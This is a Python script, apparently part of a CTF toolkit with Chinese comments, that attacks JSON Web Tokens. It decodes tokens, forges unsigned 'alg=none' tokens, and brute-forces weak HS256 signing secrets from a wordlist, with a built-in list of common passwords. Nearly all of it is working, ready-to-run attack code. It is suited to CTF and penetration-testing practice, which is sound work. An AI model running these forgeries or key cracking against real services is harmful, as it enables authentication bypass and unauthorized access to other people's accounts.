#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""jwt_attack.py — JWT 解析 / alg=none 伪造 / HS256 弱密钥字典爆破（CTFkit 原创 · web 扩展）

动作：
  decode  解出 header / payload（base64url 自动补填充），提示 alg、exp 等
  none    伪造 alg=none 的两版 token（去掉签名 / 尾部留点），看服务端是否接受无签名
  brute   拿字典对 HS256 做 HMAC-SHA256 比对找弱密钥（--secrets 内联逗号分隔 + --wordlist 文件）

用法示例：
    python scripts/web/21_extra/jwt_attack.py --token "eyJ..." --mode decode
    python scripts/web/21_extra/jwt_attack.py --token "eyJ..." --mode brute --secrets "secret,password,123456"
"""
import argparse
import base64
import hashlib
import hmac
import json
import sys

DEFAULT_SECRETS = ["secret", "password", "123456", "admin", "jwt", "key", "changeme", "flag", "test"]


def b64d(s):
    s = s.strip()
    pad = "=" * ((4 - len(s) % 4) % 4)
    return base64.urlsafe_b64decode(s + pad)


def b64e(raw):
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")


def parse(token):
    parts = token.strip().split(".")
    if len(parts) != 3:
        raise ValueError("不是三段式 JWT（应为 header.payload.signature）")
    header = json.loads(b64d(parts[0]).decode("utf-8"))
    payload = json.loads(b64d(parts[1]).decode("utf-8"))
    return parts, header, payload


def main():
    ap = argparse.ArgumentParser(description="JWT 工具：decode 解析 / none 伪造 alg=none / brute 爆破 HS256 弱密钥",
                                 epilog="示例: jwt_attack.py --token \"eyJ...\" --mode brute --secrets \"secret,123456\"")
    ap.add_argument("--token", required=True, help="JWT 字符串（header.payload.signature）")
    ap.add_argument("--mode", choices=["decode", "none", "brute"], default="decode", help="动作")
    ap.add_argument("--secrets", default="", help="brute：内联候选密钥（逗号分隔）")
    ap.add_argument("--wordlist", default="", help="brute：字典文件路径（每行一个）")
    ap.add_argument("--json", action="store_true")
    a = ap.parse_args()
    try:
        parts, header, payload = parse(a.token)
    except Exception as e:
        msg = "解析 JWT 失败: %s" % e
        print(json.dumps({"ok": False, "error": msg}, ensure_ascii=False) if a.json else "[!] " + msg)
        return 2
    sig_b64 = parts[2]
    findings = []
    alg = str(header.get("alg", ""))
    if alg.lower() == "none":
        findings.append("header 里 alg=none（服务端若接受无签名 token 可任意伪造）")
    if isinstance(payload, dict) and "exp" in payload:
        findings.append("payload 带 exp=%s（过期时间戳，注意是否校验）" % payload.get("exp"))

    payload_obj = {"ok": True, "header": header, "payload": payload, "alg": alg,
                   "sig_len": len(b64d(sig_b64)) if sig_b64 else 0, "findings": findings}
    log = ["[JWT] alg=%s 签名长度=%d" % (alg, payload_obj["sig_len"]),
           "  header : %s" % json.dumps(header, ensure_ascii=False),
           "  payload: %s" % json.dumps(payload, ensure_ascii=False)]
    log += ["  [!] " + f for f in findings]

    if a.mode == "none":
        h2 = dict(header)
        h2["alg"] = "none"
        body = b64e(json.dumps(h2, separators=(",", ":")).encode()) + "." + parts[1]
        forged = [body + ".", body]   # 结尾带点（标准三段）与不带点两版
        payload_obj["forged"] = forged
        log += ["[none 伪造 1] " + forged[0], "[none 伪造 2] " + forged[1]]
    elif a.mode == "brute":
        cands = [s.strip() for s in a.secrets.replace("，", ",").split(",") if s.strip()] or []
        if a.wordlist:
            try:
                with open(a.wordlist, encoding="utf-8", errors="replace") as f:
                    cands += [ln.strip() for ln in f if ln.strip()]
            except OSError as e:
                print(json.dumps({"ok": False, "error": "读不到 wordlist: %s" % e}, ensure_ascii=False) if a.json else "[!] 读不到 wordlist")
                return 2
        if not cands:
            cands = DEFAULT_SECRETS
        cands = list(dict.fromkeys(cands))
        signing_input = (parts[0] + "." + parts[1]).encode()
        try:
            target = b64d(sig_b64)
        except Exception:
            target = b""
        if alg.upper() != "HS256":
            findings.append("注意：当前 alg=%s，brute 只按 HS256 校验" % alg)
        found = None
        for sec in cands:
            if hmac.new(sec.encode("utf-8"), signing_input, hashlib.sha256).digest() == target and target:
                found = sec
                break
        payload_obj["tried"] = len(cands)
        payload_obj["found_secret"] = found
        if found:
            findings.append("弱密钥命中: %r（HS256 密钥可被字典爆破）" % found)
            log.append("[爆破] 命中弱密钥: %r（试了 %d 个）" % (found, len(cands)))
        else:
            log.append("[爆破] 试了 %d 个候选，没命中" % len(cands))
    print(json.dumps(payload_obj, ensure_ascii=False, indent=1) if a.json else "\n".join(log))
    return 0


if __name__ == "__main__":
    sys.exit(main())